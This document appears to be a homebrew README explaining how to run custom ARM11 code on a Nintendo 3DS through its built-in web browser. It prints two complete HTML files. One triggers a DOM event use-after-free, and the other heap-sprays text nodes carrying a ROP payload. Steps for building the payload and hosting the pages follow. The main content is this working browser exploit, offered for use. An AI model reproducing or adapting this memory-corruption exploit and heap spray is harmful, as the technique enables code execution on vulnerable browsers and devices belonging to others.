## Writing your ARM11 Payload

1. Open up ```code.c```
2. Insert the code you wish to run in the ```uvl_entry``` function. Note that all code is position independent and read-only! This means you cannot have non-const global variables. You may wish to call functions from Spider's code by creating function pointers that point into Spider.

## Building

1. Get the ARM EABI toolchain here: [https://launchpad.net/gcc-arm-embedded/+download]
2. Make sure your PATH variable set accordingly to use the toolchin
3. Run ```make```
4. Copy ```code.bin``` to your 3DS SD card if you wish to run code.

## Converting ROP to JS

1. Compile "browserify" with ```gcc -o browserify browserify.c```
2. Run ```browserify LoadCode.dat > js_output.txt``` and your JS payload will be in ```js_output.txt``

## Loading Your Code

1. Create a new HTML file named "frame.html" with the contents below taken from Gateway's site.
```html
<html>
	<head>
		<script>
			var nb = 0;
			function handleBeforeLoad() {
				if (++nb == 1) {
					p.addEventListener('DOMSubtreeModified', parent.dsm, false);
				} else if (nb == 2) {
					p.removeChild(f);
				}
			}
			
			function documentLoaded() {
				f = window.frameElement;
				p = f.parentNode;
				var o = document.createElement("object");
				o.addEventListener('beforeload', handleBeforeLoad, false);
				document.body.appendChild(o);
			}

			window.onload = documentLoaded;
		</script>
	</head>
	<body>
		KEKEKEKEK...
	</body>
</html>
```
2. Create a new HTML file named "exploit.html" with the contents below
```html
<html>
<head>
<style>
	body {
		color:white;
		background:black;
	}
	
	
</style>
<script>
	function magicfun(mem, size, v) {
		var a = new Array(size - 20);
		nv = v + unescape("%ucccc");
		for (var j = 0; j < a.length / (v.length / 4); j++) a[j] = nv;
		var t = document.createTextNode(String.fromCharCode.apply(null, new Array(a)));

		mem.push(t);
	}

	function dsm(evnt) {
	    var mem = [];

		for (var j = 20; j < 430; j++) {
			magicfun(mem, j, unescape("YOUR PAYLOAD HERE"));
		}
	}
</script>
</head>
<body>
        <h1 align="center">LOADING ROP...</h1>
        <iframe width=0 height=0 src="frame.html"></iframe>
</body>
</html>
```
3. Replace ```YOUR PAYLOAD HERE``` with the output of "browserify" (copy from ```js_output.txt``` if you followed the steps above)
4. Host "frame.html" and "exploit.html" on a local web server and visit it on your 3DS.